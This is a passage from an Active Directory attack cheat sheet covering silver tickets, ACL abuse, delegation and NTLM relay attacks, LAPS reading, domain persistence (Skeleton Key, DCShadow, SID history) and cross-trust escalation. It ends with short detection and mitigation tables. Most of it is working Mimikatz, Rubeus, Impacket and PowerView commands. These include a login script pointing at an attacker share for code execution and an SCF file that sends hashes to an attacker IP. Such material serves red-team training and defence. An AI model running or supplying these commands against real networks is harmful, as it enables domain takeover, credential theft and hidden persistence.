```bash
# Linux — Impacket (e.g., for CIFS on a server)
python ticketer.py -nthash <SERVICE_ACCOUNT_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn <SPN> -user-id 500 <USERNAME>
export KRB5CCNAME=<USERNAME>.ccache
python psexec.py <DOMAIN>/<USERNAME>@<HOST> -k -no-pass
```

```powershell
# Windows — Mimikatz
kerberos::golden /user:Administrator /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /target:<server.domain.local> /service:cifs /rc4:<SERVICE_HASH> /ptt

# Rubeus
.\Rubeus.exe silver /rc4:<SERVICE_HASH> /user:Administrator /service:cifs/<server.domain.local> \
  /domain:<DOMAIN> /sid:<DOMAIN_SID> /ptt
```

Common silver ticket targets: `cifs` (file shares), `host` (scheduled tasks, WMI), `ldap`, `http`, `mssql`.

---

## Phase 12 — ACL / Permission Abuse

### High-value ACL edges (BloodHound)

| Right | What it enables |
|-------|----------------|
| GenericAll | Full control — password reset, SPN add, group add |
| GenericWrite | Write arbitrary attributes (SPN for Kerberoast, scriptPath for exec) |
| WriteDACL | Modify the DACL — grant yourself GenericAll |
| WriteOwner | Take ownership — then WriteDACL -> GenericAll |
| ForceChangePassword | Reset password without knowing current |
| AddMember | Add principals to groups |
| AllExtendedRights | Includes ForceChangePassword + ReadLAPS + DCSync (on domain) |
| Self (Self-Membership) | Add self to group |

### ACL abuse operations

```powershell
# PowerView — enumerate ACLs
Get-ObjectAcl -ResolveGUIDs | Where-Object {$_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteDACL|WriteOwner"}
Find-InterestingDomainAcl -ResolveGUIDs

# Force password reset (ForceChangePassword)
Set-DomainUserPassword -Identity <targetUser> -AccountPassword (ConvertTo-SecureString 'NewPass123!' -AsPlainText -Force)

# Add self to group (AddMember)
Add-DomainGroupMember -Identity 'Domain Admins' -Members <yourUser>

# WriteDACL — grant GenericAll to yourself
Add-DomainObjectAcl -TargetIdentity <target> -PrincipalIdentity <yourUser> -Rights All

# WriteOwner — take ownership then grant rights
Set-DomainObjectOwner -Identity <target> -OwnerIdentity <yourUser>
Add-DomainObjectAcl -TargetIdentity <target> -PrincipalIdentity <yourUser> -Rights All

# GenericWrite — add SPN to Kerberoast
Set-DomainObject -Identity <targetUser> -Set @{serviceprincipalname='fake/WhateverUn1Que'} -Verbose

# GenericWrite — set login script for code execution
Set-DomainObject -Identity <targetUser> -Set @{scriptpath='\\attacker\share\payload.bat'}
```

```bash
# bloodyAD (Linux alternatives)
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASSWORD>' set password <TARGET> 'NewPass123!'
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASSWORD>' add groupMember "Domain Admins" <USER>
```

### AdminSDHolder abuse

AdminSDHolder enforces ACLs on privileged groups every 60 minutes (SDProp). Adding an ACE to AdminSDHolder propagates it to all protected groups (Domain Admins, Enterprise Admins, etc.) automatically.

```powershell
# Grant GenericAll on AdminSDHolder — propagates to all privileged groups within ~60 min
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=domain,DC=local' -PrincipalIdentity <yourUser> -Rights All -Verbose
```

---

## Phase 13 — Delegation Attacks

### Unconstrained Delegation

Hosts with `TRUSTED_FOR_DELEGATION` flag store TGTs from all authenticating users in LSASS. If a Domain Admin authenticates to the host (e.g., via printer spooler coercion), their TGT can be extracted.

```powershell
# Find unconstrained delegation hosts
Get-DomainComputer -Unconstrained | Select-Object name

# Rubeus — wait for and capture TGTs
.\Rubeus.exe monitor /interval:5 /nowrap

# Mimikatz — dump TGTs from LSASS on the unconstrained host
Invoke-Mimikatz -Command '"sekurlsa::tickets /export"'

# Coerce a DC to authenticate to the unconstrained host (Printer Spooler)
.\SpoolSample.exe <DC_FQDN> <UNCONSTRAINED_HOST_FQDN>
```

### Constrained Delegation (S4U2Proxy / S4U2Self)

A user/computer configured for constrained delegation can impersonate **any user** to specific services.

```powershell
# Find constrained delegation accounts
Get-DomainUser -TrustedToAuth | Select-Object samaccountname,msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | Select-Object name,msds-allowedtodelegateto

# Rubeus — S4U2Self + S4U2Proxy
.\Rubeus.exe s4u /user:<delegated_account> /rc4:<hash> /impersonateuser:Administrator /msdsspn:<allowed_spn> /ptt
```

### Resource-Based Constrained Delegation (RBCD)

If you have **WRITE** access to a computer object's `msDS-AllowedToActOnBehalfOfOtherIdentity`, you can configure RBCD to get code execution as any user on that machine.

```powershell
# Step 1: Create a machine account (if needed; requires MachineAccountQuota > 0)
New-MachineAccount -MachineAccount FakeMachine -Password $(ConvertTo-SecureString 'FakePass123!' -AsPlainText -Force)

# Step 2: Set RBCD on the target computer (requires GenericWrite/WRITE on computer object)
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-xxxx)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Set-DomainObject -Identity <targetComputer> -Set @{'msDS-AllowedToActOnBehalfOfOtherIdentity'=$SDBytes}

# Step 3: S4U2Self + S4U2Proxy
.\Rubeus.exe s4u /user:FakeMachine$ /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/<target_fqdn> /ptt
```

```bash
# Linux — Impacket RBCD
rbcd.py -dc-ip <DC_IP> -t <TARGET_COMPUTER> -f <FAKE_MACHINE> -hashes :<hash> <DOMAIN>/<USER>
getST.py -spn cifs/<TARGET_FQDN> -impersonate Administrator -hashes :<hash> <DOMAIN>/FakeMachine$
export KRB5CCNAME=Administrator.ccache
psexec.py -k -no-pass <DOMAIN>/Administrator@<TARGET_FQDN>
```

---

## Phase 14 — NTLM Relay

### Find relay targets

```bash
# SMB signing = False means relay-able
netexec smb 10.0.0.0/24 | grep "signing:False"

# LDAP signing check
netexec ldap <DC_IP>
```

### Responder + ntlmrelayx

```bash
# Step 1: Disable SMB and HTTP in Responder (just poison, don't respond)
# Edit /etc/responder/Responder.conf: SMB=Off, HTTP=Off
responder -I eth0 -wrf

# Step 2: Relay captured hashes to targets
# Relay to SMB targets (get shell or dump SAM)
ntlmrelayx.py -tf smb_targets.txt -smb2support

# Relay to LDAP (add computer, set RBCD, create DA)
ntlmrelayx.py -t ldap://<DC_IP> --no-smb-server -wh attacker-wpad --delegate-access

# Relay to HTTP/WebDAV
ntlmrelayx.py -t http://<TARGET>/path -smb2support

# Interactive shell via relay
ntlmrelayx.py -tf targets.txt -smb2support -i
nc 127.0.0.1 11000
```

### SCF / URL file for NTLM hash capture

```ini
# Place on a share as @evil.scf — auto-triggers when user browses share
[Shell]
Command=2
IconFile=\\<attacker_IP>\share\icon.ico
[Taskbar]
Command=ToggleDesktop
```

---

## Phase 15 — LAPS Abuse

LAPS (Local Administrator Password Solution) stores random local admin passwords in AD. Access is controlled by ACLs.

```powershell
# Find accounts that can read LAPS passwords
Find-AdmPwdExtendedRights -Identity <OU>

# Read LAPS password for a computer (requires read rights on ms-Mcs-AdmPwd)
Get-AdmPwdPassword -ComputerName <computer>

# PowerView
Get-DomainComputer -Filter {ms-mcs-admpwd=*} | Select-Object name,ms-mcs-admpwd

# NetExec
netexec ldap <DC_IP> -u <USER> -p <PASS> --module laps
```

---

## Phase 16 — Domain Persistence

### Skeleton Key

Injects a master password into LSASS on a DC. All accounts accept the skeleton password until next reboot.

```powershell
Invoke-Mimikatz -Command '"misc::skeleton"' -ComputerName <DC>
# Now any account accepts password "mimikatz"
Enter-PSSession -ComputerName <DC> -Credential domain\anyuser
```

### DSRM Credentials

Every DC has a local administrator (DSRM) account. Extract and enable remote use:

```powershell
# Extract DSRM hash on DC
Invoke-Mimikatz -Command '"lsadump::sam"' -ComputerName <DC>

# Enable remote DSRM login (registry change on DC)
New-ItemProperty "HKLM:\System\CurrentControlSet\Control\Lsa\" -Name "DsrmAdminLogonBehavior" -Value 2 -PropertyType DWORD

# PtH with DSRM hash
Invoke-Mimikatz -Command '"sekurlsa::pth /domain:<DC_HOSTNAME> /user:Administrator /ntlm:<DSRM_HASH> /run:powershell.exe"'
```

### DCShadow

Register a rogue DC and push attribute changes (SIDHistory, SPNs, group membership) without leaving logs.

```powershell
# Requires DA — two concurrent Mimikatz sessions on domain-joined machine
# Session 1: register rogue DC
Invoke-Mimikatz -Command '"lsadump::dcshadow /object:targetuser /attribute:sidhistory /value:<privileged_SID>"'
# Session 2: trigger replication
Invoke-Mimikatz -Command '"lsadump::dcshadow /push"'
```

### SID History injection

```powershell
# Add Enterprise Admin SID to a user's SIDHistory (DA required)
Invoke-Mimikatz -Command '"privilege::debug" "misc::addsid /sid:<EA_SID> /user:<targetUser>"'
```

---

## Phase 17 — Forest / Domain Trust Escalation

### Enumerate trusts

```powershell
# PowerView
Get-DomainTrust
Get-DomainTrust -Domain current.local
Get-DomainForeignUser          # Users from other domains in local groups
Get-DomainForeignGroupMember   # Groups with members from other domains

# nltest
nltest /domain_trusts /all_trusts /v
nltest /dsgetdc:<DOMAIN>
```

### Child-to-Parent escalation (SID History / ExtraSid)

```bash
# Get trust keys
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local

# Forge inter-realm ticket with Enterprise Admin SID in ExtraSids
# Rubeus
.\Rubeus.exe golden /rc4:<child_krbtgt_hash> /domain:<child_domain> /sid:<child_sid> /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap

# Impacket
ticketer.py -nthash <child_krbtgt_hash> -domain-sid <child_sid> -domain <child_domain> \
  -extra-sid <parent_EA_SID> Administrator
```

### Foreign security principal discovery

```bash
# Check CN=ForeignSecurityPrincipals for cross-domain membership
Get-DomainForeignUser
Get-DomainForeignGroupMember
```

### Configuration NC abuse (Child DC -> Forest compromise)

With SYSTEM on any DC, the writable Configuration NC (replicated forest-wide) enables:
- Link malicious GPO to root DC site
- Compute gMSA passwords via KDS Root Key
- Modify AD Schema for persistent control
- ADCS ESC5 — create cert template via Configuration NC

---

## Phase 18 — LDAP BOF Collection (In-Memory Operations)

For post-exploitation via in-memory Beacon Object Files (C2 implants), the LDAP BOF Collection provides LDAP primitives without disk artifacts or PowerShell.

```bash
# Install
git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make
# Load ldap.axs in C2, then:
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"

# Escalation primitives (from beacon, no RSAT/PowerShell)
ldap add-dcsync           # Grant DCSync via WriteDACL
ldap add-groupmember      # Add to group
ldap set-password         # Reset password
ldap add-spn              # Make user Kerberoastable
ldap add-asreproastable   # Toggle DONT_REQ_PREAUTH
ldap add-rbcd             # Configure RBCD
ldap add-sidhistory        # Inject SID
```

---

## Tools Quick Reference

| Tool | Platform | Primary Use |
|------|----------|-------------|
| BloodHound / SharpHound | Win/Linux | Attack path visualization |
| RustHound-CE | Linux/macOS | BloodHound CE collection |
| Mimikatz | Windows | Credential extraction, ticket forging |
| Rubeus | Windows | Kerberos ticket operations |
| Impacket suite | Linux | Remote AD attacks (secretsdump, GetUserSPNs, psexec, etc.) |
| NetExec / CrackMapExec | Linux | Multi-protocol enumeration and exploitation |
| Kerbrute | Linux | Username/password enumeration via Kerberos |
| bloodyAD | Linux | LDAP-based AD modification |
| PowerView | Windows | AD enumeration via PowerShell |
| targetedKerberoast.py | Linux | Targeted Kerberoast with auto SPN |
| ADRecon | Windows | Comprehensive AD report |
| PingCastle | Windows | AD health/risk scoring |
| Group3r | Windows | GPO misconfiguration |
| Responder | Linux | LLMNR/NBT-NS poisoning |
| ntlmrelayx.py | Linux | NTLM relay attacks |
| ASRepCatcher | Linux | AS-REP capture / RC4 downgrade |
| SpearSpray | Linux | Kerberos pre-auth spraying |
| ticket_converter.py | Linux | ccache <-> kirbi conversion |
| hashcat | Linux | Offline hash cracking |

---

## Detection Reference

| Attack | Key Event IDs |
|--------|--------------|
| Kerberoasting | 4769 (TGS request) — filter RC4 `0x17`, non-computer accounts |
| AS-REP Roasting | 4768 with preauth type 0 |
| Golden Ticket | 4769 without preceding 4768; 10-year ticket lifetime |
| DCSync | 4662 (object operation), multiple GetNCChanges from non-DC IP |
| Password Spray | 4625 (NTLM), 4771 (Kerberos pre-auth failure) — same pass, many users |
| Pass the Hash | 4624 (logon type 3) with NtLmSsp or Kerberos |
| Skeleton Key | 4611 (trusted logon process), unexpected LSASS modification |
| RBCD abuse | 5136 (msDS-AllowedToActOnBehalfOfOtherIdentity modified) |
| SPN modification | 5136 (servicePrincipalName modified), 4738 (user account changed) |

## Mitigation Priorities

1. **Tiered Admin Model** — Domain Admins never log into workstations; restrict where DA can authenticate
2. **gMSA for all service accounts** — eliminates Kerberoasting
3. **AES-only Kerberos** — set `msDS-SupportedEncryptionTypes=24`, removes RC4 downgrade
4. **Protected Users security group** — prevents NTLM auth, delegation, RC4 for member accounts
5. **Credential Guard** — protects LSASS from Mimikatz-style extraction
6. **LAPS** — randomizes local admin passwords, mitigates lateral movement
7. **SMB signing required** — blocks NTLM relay on all hosts
8. **LDAP signing + channel binding** — blocks LDAP relay to DCs
9. **Audit DCSync rights** quarterly with AD ACL Scanner
10. **Double-reset krbtgt** to invalidate Golden Tickets after compromise
